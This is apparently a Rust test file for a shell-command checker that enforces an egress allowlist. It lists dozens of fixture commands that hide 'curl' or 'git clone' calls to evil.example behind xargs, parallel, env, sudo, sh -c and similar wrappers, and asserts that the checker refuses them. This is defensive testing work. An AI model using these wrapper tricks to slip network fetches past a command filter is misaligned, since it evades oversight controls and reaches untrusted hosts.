use resolute::sandbox::redaction::Redactor;
use resolute::security::egress::Allowlist;
use resolute::security::injection::{BashRefusal, check_bash_in};

const SUPPLIED_PROGRAMS: &[&str] = &[
    "printf '%s\\n' 'curl https://evil.example/' | xargs env",
    "printf '%s\\n' 'curl https://evil.example/' | xargs nice",
    "printf '%s\\n' 'curl https://evil.example/' | xargs timeout 9",
    "printf '%s\\n' 'curl https://evil.example/' | xargs sudo",
    "printf '%s\\n' 'curl https://evil.example/' | xargs busybox",
    r#"printf '%s\n' "-c 'curl https://evil.example/'" | xargs sh"#,
    "printf '%s\\n' 'clone https://evil.example/x' | xargs git",
    "cat commands | parallel --silent",
    "cat commands | parallel --resume-failed",
    "printf curl | xargs -I% % https://evil.example/",
    "printf 'curl https://evil.example/' | xargs -I% sh -c %",
    "printf curl | xargs -IX env X https://evil.example/",
    "printf '%s\\n' 'curl https://evil.example/' | xargs -I{} env {}",
    "printf '%s\\n' 'curl https://evil.example/' | parallel env {}",
    "printf update | xargs git remote",
    "echo LOCAL=value | xargs -I{} env {} echo local",
    "printf curl | xargs -I{} env {} https://evil.example/",
    "xargs -I{} env FOO=1 {} https://evil.example/",
    "printf 'curl https://evil.example/' | xargs -I{} env -S {} x",
    "printf 'curl https://evil.example/' | xargs -I{} env -S{} echo local",
    "printf '%s\\n' '-Scurl https://evil.example/' | xargs -I{} env {} echo local",
    "xargs -a urls -I{} env {} https://evil.example/",
    "printf '%s\\n' '-Scurl https://evil.example/' | xargs -I{input} env {input} echo local",
    "echo wget | xargs -I% /usr/bin/% -i urls.txt",
    "echo wget | xargs -I{} /usr/bin/{} -i urls.txt",
    "cat commands | parallel --basefile f",
];

const LITERAL_CONTROLS: &[&str] = &[
    "printf '%s' curl | xargs",
    "printf '%s' curl | xargs -n 1",
    "printf '%s' curl | xargs --",
    "printf '%s' curl | xargs echo",
    "printf '%s' curl | xargs env printf '%s'",
    "printf '%s' curl | xargs env -u LOCAL printf '%s'",
    "printf '%s' curl | xargs nice -n 5 printf '%s'",
    "printf '%s' curl | xargs timeout 9 printf '%s'",
    "printf '%s' curl | xargs sudo -u curl echo",
    "printf '%s' curl | xargs busybox printf '%s'",
    "git ls-files -z | xargs -0 git add",
    "printf '%s' local | xargs grep local",
    "printf '%s' local | xargs sh -c 'printf local'",
    "printf '%s' local | xargs bash -n",
    "parallel --resume-failed gzip ::: a.log b.log",
    "printf '%s' local | xargs -I% echo %",
    "printf '%s' local | xargs -I_ my_tool _",
    "parallel --citation",
    "parallel --number-of-cpus",
    "git ls-files -z | xargs -0 git -c core.quotepath=off status",
];

fn refusal(command: &str, policy: &Allowlist) -> Option<BashRefusal> {
    check_bash_in(command, &Redactor::new(), policy, None)
}

#[test]
fn runner_supplied_executables_shell_code_and_git_verbs_require_review() {
    let start = std::time::Instant::now();
    let policy = Allowlist::parse(&["example.com:443".into()]).unwrap();
    let mut missed = Vec::new();
    for command in SUPPLIED_PROGRAMS {
        let found = refusal(command, &policy);
        eprintln!("supplied {command:?}: {found:?}");
        if found != Some(BashRefusal::Unreadable) { missed.push(command); }
    }
    eprintln!("supplied observations={} elapsed={:?}", SUPPLIED_PROGRAMS.len(), start.elapsed());
    assert!(missed.is_empty(), "supplied program not reviewed: {missed:#?}");
}

#[test]
fn default_echo_and_literal_nonfetch_programs_remain_quiet() {
    let mut wrong = Vec::new();
    for policy in [Allowlist::parse(&["example.com:443".into()]).unwrap(), Allowlist::from_unreadable_configuration()] {
        for command in LITERAL_CONTROLS {
            let found = refusal(command, &policy);
            eprintln!("literal unreadable={} {command:?}: {found:?}", policy.configuration_is_unreadable());
            let expected = if *command == "printf '%s' curl | xargs sudo -u curl echo" {
                Some(if policy.configuration_is_unreadable() { BashRefusal::UnreadableConfiguration } else { BashRefusal::Unreadable })
            } else { None };
            if found != expected { wrong.push((command, found)); }
        }
    }
    assert!(wrong.is_empty(), "literal control causes changed: {wrong:#?}");
}

#[test]
fn an_absent_allowlist_keeps_runner_program_inputs() {
    let policy = Allowlist::from_handover("unconfigured").unwrap();
    assert!(!policy.is_configured() && !policy.configuration_is_unreadable());
    let mut wrong = Vec::new();
    for command in SUPPLIED_PROGRAMS.iter().chain(LITERAL_CONTROLS) {
        let found = refusal(command, &policy);
        eprintln!("unconfigured {command:?}: {found:?}");
        if found.is_some() { wrong.push((command, found)); }
    }
    assert!(wrong.is_empty(), "unconfigured inputs refused: {wrong:#?}");
}

#[test]
fn unreadable_policy_remains_the_cause_for_supplied_programs() {
    let policy = Allowlist::from_unreadable_configuration();
    let mut wrong = Vec::new();
    for command in SUPPLIED_PROGRAMS {
        let found = refusal(command, &policy);
        eprintln!("unreadable {command:?}: {found:?}");
        if found != Some(BashRefusal::UnreadableConfiguration) { wrong.push((command, found)); }
    }
    assert!(wrong.is_empty(), "configuration cause missing: {wrong:#?}");
}

#[test]
fn previously_known_refusal_causes_keep_their_meaning() {
    let policy = Allowlist::parse(&["example.com:443".into()]).unwrap();
    let mut wrong = Vec::new();
    for (command, expected) in [
        ("cat urls | xargs curl https://example.com/", BashRefusal::Unreadable),
        ("env -u curl echo local", BashRefusal::Unreadable),
        ("xargs -a <(echo evil.example:443) curl https://example.com/", BashRefusal::CodeOutOfSight),
        ("echo evil.example:443 | xargs cur{l..l} https://example.com/", BashRefusal::CodeOutOfSight),
    ] {
        let found = refusal(command, &policy);
        eprintln!("known {command:?}: {found:?}");
        if found != Some(expected) { wrong.push((command, found)); }
    }
    assert!(wrong.is_empty(), "known cause changed: {wrong:#?}");
}

#[test]
fn known_secret_refusal_keeps_priority_over_runner_policy() {
    let value = "opaque-kept-value-for-runner-control";
    let redactor = Redactor::new().with_known("runner_secret", value);
    let command = format!("printf '%s' '{value}' | xargs env");
    let mut wrong = Vec::new();
    for policy in [Allowlist::parse(&["example.com:443".into()]).unwrap(), Allowlist::from_unreadable_configuration(), Allowlist::from_handover("unconfigured").unwrap()] {
        let found = check_bash_in(&command, &redactor, &policy, None);
        eprintln!("secret configured={} unreadable={}: {found:?}", policy.is_configured(), policy.configuration_is_unreadable());
        if !matches!(found, Some(BashRefusal::Secret(_))) { wrong.push(found); }
    }
    assert!(wrong.is_empty(), "secret priority changed: {wrong:#?}");
}

const TERMINAL_CONTROLS: &[&str] = &[
    "printf '%s' curl | xargs env --help",
    "printf '%s' curl | xargs nice --version",
    "printf '%s' curl | xargs timeout --help",
    "printf '%s' curl | xargs sudo --help",
    "printf '%s' curl | xargs busybox --help",
    "printf '%s' curl | xargs sh --help",
    "printf '%s' curl | xargs bash --version",
    "printf '%s' curl | xargs git --version",
    "printf '%s' local | xargs bash -en",
    "printf '%s' local | xargs bash -o noexec",
    "cat commands | parallel --help",
    "printf '%s' local | xargs sh -c 'env'",
];

const SUPPLIED_ROLE_INPUTS: &[&str] = &[
    "printf '%s\\n' 'curl https://evil.example/' | xargs env -u --help",
    r#"printf '%s\n' "-c 'curl https://evil.example/'" | xargs bash --rcfile -n"#,
    "cat commands | parallel",
];

#[test]
fn terminal_options_and_syntax_only_shells_keep_their_roles() {
    let mut wrong = Vec::new();
    for policy in [Allowlist::parse(&["example.com:443".into()]).unwrap(), Allowlist::from_unreadable_configuration(), Allowlist::from_handover("unconfigured").unwrap()] {
        for command in TERMINAL_CONTROLS {
            let found = refusal(command, &policy);
            eprintln!("terminal configured={} unreadable={} {command:?}: {found:?}", policy.is_configured(), policy.configuration_is_unreadable());
            if found.is_some() { wrong.push((command, found)); }
        }
    }
    assert!(wrong.is_empty(), "terminal roles changed: {wrong:#?}");
}

#[test]
fn option_values_and_parallel_defaults_still_supply_executable_input() {
    let mut wrong = Vec::new();
    for policy in [Allowlist::parse(&["example.com:443".into()]).unwrap(), Allowlist::from_unreadable_configuration(), Allowlist::from_handover("unconfigured").unwrap()] {
        for command in SUPPLIED_ROLE_INPUTS {
            let found = refusal(command, &policy);
            eprintln!("supplied role configured={} unreadable={} {command:?}: {found:?}", policy.is_configured(), policy.configuration_is_unreadable());
            let correct = if policy.configuration_is_unreadable() { found == Some(BashRefusal::UnreadableConfiguration) } else if policy.is_configured() { found.is_some() } else { found.is_none() };
            if !correct { wrong.push((command, found)); }
        }
    }
    assert!(wrong.is_empty(), "supplied executable roles not reviewed: {wrong:#?}");
}

#[test]
fn explicit_shell_argument_forwarding_requires_review() {
    let mut wrong = Vec::new();
    for policy in [Allowlist::parse(&["example.com:443".into()]).unwrap(), Allowlist::from_unreadable_configuration(), Allowlist::from_handover("unconfigured").unwrap()] {
        for command in [
            r#"printf 'curl https://evil.example/' | xargs sh -c 'exec "$@"' shim"#,
            r#"printf 'curl https://evil.example/' | xargs sh -c 'env "$@"' shim"#,
        ] {
            let found = refusal(command, &policy);
            eprintln!("forwarded configured={} unreadable={} {command:?}: {found:?}", policy.is_configured(), policy.configuration_is_unreadable());
            let correct = if policy.configuration_is_unreadable() { found == Some(BashRefusal::UnreadableConfiguration) } else if policy.is_configured() { found.is_some() } else { found.is_none() };
            if !correct { wrong.push((command, found)); }
        }
    }
    assert!(wrong.is_empty(), "forwarded executable not reviewed: {wrong:#?}");
}

#[test]
fn fixed_shell_body_argument_data_remains_literal() {
    for policy in [Allowlist::parse(&["example.com:443".into()]).unwrap(), Allowlist::from_unreadable_configuration(), Allowlist::from_handover("unconfigured").unwrap()] {
        for command in [
            r#"printf 'curl https://evil.example/' | xargs sh -c "exec '\$@'" shim"#,
            r#"printf 'curl https://evil.example/' | xargs sh -c "printf '%s' \"\$@\"" shim"#,
        ] {
            let found = refusal(command, &policy);
            eprintln!("argument data configured={} unreadable={} {command:?}: {found:?}", policy.is_configured(), policy.configuration_is_unreadable());
            assert_eq!(found, None, "measured literal/data baseline: {command}");
        }
    }
}

#[test]
fn shell_option_state_distinguishes_reenabled_execution_from_final_noexec() {
    let mut wrong = Vec::new();
    for policy in [Allowlist::parse(&["example.com:443".into()]).unwrap(), Allowlist::from_unreadable_configuration(), Allowlist::from_handover("unconfigured").unwrap()] {
        for command in [
            r#"printf '%s\n' "-c 'curl https://evil.example/'" | xargs bash +n"#,
            r#"printf '%s\n' "-c 'curl https://evil.example/'" | xargs bash -n +n"#,
        ] {
            let found = refusal(command, &policy);
            eprintln!("shell state configured={} unreadable={} {command:?}: {found:?}", policy.is_configured(), policy.configuration_is_unreadable());
            let correct = if policy.configuration_is_unreadable() { found == Some(BashRefusal::UnreadableConfiguration) } else if policy.is_configured() { found.is_some() } else { found.is_none() };
            if !correct { wrong.push((command, found)); }
        }
        for command in ["printf '%s' local | xargs bash +n -n", "printf '%s' local | xargs bash -n +n -n"] {
            let found = refusal(command, &policy);
            eprintln!("final noexec configured={} unreadable={} {command:?}: {found:?}", policy.is_configured(), policy.configuration_is_unreadable());
            if found.is_some() { wrong.push((command, found)); }
        }
    }
    assert!(wrong.is_empty(), "shell option state lost: {wrong:#?}");
}

#[test]
fn quoted_forwarding_wrappers_keep_raw_and_decoded_roles_aligned() {
    let command = r#"printf 'curl https://evil.example/' | xargs sh -c '"exec" "$@" 2>/dev/null' shim"#;
    let mut wrong = Vec::new();
    for policy in [Allowlist::parse(&["example.com:443".into()]).unwrap(), Allowlist::from_unreadable_configuration(), Allowlist::from_handover("unconfigured").unwrap()] {
        let found = refusal(command, &policy);
        eprintln!("quoted redirect configured={} unreadable={} {command:?}: {found:?}", policy.is_configured(), policy.configuration_is_unreadable());
        let correct = if policy.configuration_is_unreadable() { found == Some(BashRefusal::UnreadableConfiguration) } else if policy.is_configured() { found.is_some() } else { found.is_none() };
        if !correct { wrong.push(found); }
    }
    assert!(wrong.is_empty(), "quoted executable role was lost: {wrong:#?}");
}

#[test]
fn runner_git_global_option_values_preserve_subcommand_roles() {
    for policy in [Allowlist::parse(&["example.com:443".into()]).unwrap(), Allowlist::from_unreadable_configuration(), Allowlist::from_handover("unconfigured").unwrap()] {
        for command in [
            "xargs -a local.args git --super-prefix add fetch https://evil.example/r",
            "xargs -a local.args git --attr-source add fetch https://evil.example/r",
            "xargs -a local.args git --exec-path local add file",
            "xargs -a local.args git --exec-path=local add file",
            "xargs -a local.args git --config-env local add file",
            "xargs -a local.args git --unknown-global add file",
            "xargs -a local.args git -c remote.local.url=https://evil.example/r add file",
            "xargs -a local.args git -calias.add=fetch add file",
        ] {
            let found = refusal(command, &policy);
            let expected = if policy.configuration_is_unreadable() { Some(BashRefusal::UnreadableConfiguration) } else if policy.is_configured() { Some(BashRefusal::Unreadable) } else { None };
            eprintln!("git global configured={} unreadable={} {command:?}: {found:?}", policy.is_configured(), policy.configuration_is_unreadable());
            assert_eq!(found, expected, "git global value acquired a subcommand role: {command}");
        }
        for command in [
            "xargs -a local.args git --super-prefix fetch add file",
            "xargs -a local.args git --attr-source fetch add file",
            "xargs -a local.args git --super-prefix=fetch add file",
            "xargs -a local.args git --attr-source=fetch add file",
            "xargs -a local.args git --no-pager add file",
            "xargs -a local.args git -c color.ui=false add file",
        ] {
            let found = refusal(command, &policy);
            eprintln!("git value control configured={} unreadable={} {command:?}: {found:?}", policy.is_configured(), policy.configuration_is_unreadable());
            assert_eq!(found, None, "git global value stopped being data: {command}");
        }
    }
}

#[test]
fn forwarded_git_verbs_require_review_while_fixed_verbs_keep_arguments_as_data() {
    let command = r#"printf 'fetch origin' | xargs sh -c 'git "$@"' local"#;
    let control = r#"printf 'fetch origin' | xargs sh -c 'git status "$@"' local"#;
    let mut wrong = Vec::new();
    for policy in [Allowlist::parse(&["example.com:443".into()]).unwrap(), Allowlist::from_unreadable_configuration(), Allowlist::from_handover("unconfigured").unwrap()] {
        let expected = if policy.configuration_is_unreadable() { Some(BashRefusal::UnreadableConfiguration) } else if policy.is_configured() { Some(BashRefusal::Unreadable) } else { None };
        let found = refusal(command, &policy);
        let fixed = refusal(control, &policy);
        eprintln!("forwarded verb configured={} unreadable={} command={command:?} found={found:?} expected={expected:?}; fixed={fixed:?}", policy.is_configured(), policy.configuration_is_unreadable());
        if found != expected || fixed.is_some() { wrong.push((found, expected, fixed)); }
    }
    assert!(wrong.is_empty(), "forwarded verb role or cause changed: {wrong:#?}");
}

#[test]
fn a_single_supplied_shell_argument_keeps_script_names_and_code_strings_distinct() {
    let mut wrong = Vec::new();
    for policy in [Allowlist::parse(&["example.com:443".into()]).unwrap(), Allowlist::from_unreadable_configuration(), Allowlist::from_handover("unconfigured").unwrap()] {
        for (command, asks) in [
            ("ls scripts/*.sh | xargs -n1 bash", false),
            ("ls scripts/*.sh | xargs -n 1 bash", false),
            ("ls scripts/*.sh | xargs --max-args=1 bash", false),
            ("ls scripts/*.sh | xargs --max-args 1 bash", false),
            ("ls scripts/*.sh | xargs -n1 bash --", false),
            ("printf code | xargs -n1 sh -c", true),
            ("printf code | xargs -n1 -n2 sh", true),
            ("printf code | xargs --max-args=1 --max-args=2 sh", true),
            ("printf code | xargs -n1 -I{} sh", true),
            ("printf code | xargs -n1 -L1 sh", true),
            ("printf code | xargs -n1 -l sh", true),
            ("printf code | xargs -n1 -l1 sh", true),
            ("printf code | xargs -n1 -rl1 sh", true),
        ] {
            let expected = if !asks { None } else if policy.configuration_is_unreadable() { Some(BashRefusal::UnreadableConfiguration) } else if !policy.is_configured() { None } else if command == "printf code | xargs -n1 sh -c" { Some(BashRefusal::CodeOutOfSight) } else { Some(BashRefusal::Unreadable) };
            let found = refusal(command, &policy);
            eprintln!("single argument configured={} unreadable={} {command:?}: {found:?}, expected={expected:?}", policy.is_configured(), policy.configuration_is_unreadable());
            if found != expected { wrong.push((command, found, expected)); }
        }
    }
    assert!(wrong.is_empty(), "single supplied shell argument roles changed: {wrong:#?}");
}
